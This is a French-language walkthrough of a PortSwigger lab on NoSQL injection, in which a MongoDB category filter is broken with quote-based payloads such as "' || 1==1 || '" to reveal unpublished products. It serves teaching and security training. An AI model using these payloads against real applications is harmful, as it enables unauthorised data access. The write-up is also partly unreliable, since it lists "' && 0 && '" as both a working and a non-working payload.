---
icon: database
---

# Détection d’une injection NoSQL

### Detecting NoSQL injection

{% embed url="https://portswigger.net/web-security/nosql-injection/lab-nosql-injection-detection" %}

**Objectif du laboratoire**

Ce laboratoire contient une application e-commerce dont le filtre de catégories repose sur une base de données **MongoDB (NoSQL)**.\
Une vulnérabilité d’injection NoSQL permet d’afficher des **produits non publiés**.

L’objectif est d’exploiter cette vulnérabilité afin de forcer l’application à retourner tous les produits, y compris ceux qui ne devraient pas être visibles.

**Contexte de l’application**

* Page e-commerce avec un filtre par catégorie.
* Exemple de requête normale

```bash
filter?category=Accessories
```

<figure><img src="../../.gitbook/assets/{B28E1DCE-F5D2-44B8-8329-FE95EBD43134}.png" alt=""><figcaption></figcaption></figure>

**Identification de la vulnérabilité**

Lorsque l’on ajoute une **apostrophe** à la fin du paramètre `category`, le serveur retourne une erreur interne :

```bash
Internal Server Error
Command failed with error 139 (JSInterpreterFailure):
SyntaxError: unterminated string literal....
```

<figure><img src="../../.gitbook/assets/{18F37E07-0E38-462B-B0A8-401D5EE6FAC5}.png" alt=""><figcaption></figcaption></figure>

Cette erreur révèle plusieurs éléments importants :

* Le backend utilise **MongoDB**.
* Les entrées utilisateur sont interprétées dans un contexte **JavaScript** côté base de données.
* L’application est vulnérable à une **injection NoSQL**.

**Exploitation de l’injection NoSQL**

L’objectif est de manipuler la condition utilisée dans la requête MongoDB afin qu’elle soit toujours vraie.

Exemples de payloads testés :

```sql
' || 1==1 || '
' || true || '
' && 0 && '
```

Ces expressions forcent la condition à être vraie, ce qui provoque l’affichage de **tous les produits**, y compris ceux non publiés

<figure><img src="../../.gitbook/assets/{AECB5589-C050-4374-9143-82AA73B05DBC}.png" alt=""><figcaption></figcaption></figure>

#### Payloads non fonctionnels (à titre de comparaison)

```sql
' && 0 && '
' || 1==2 || '
```

Ces conditions sont évaluées comme fausses et ne retournent aucun produit

<figure><img src="../../.gitbook/assets/{90BE3977-6929-43AB-82A1-425DB8A7C8DD}.png" alt=""><figcaption></figcaption></figure>
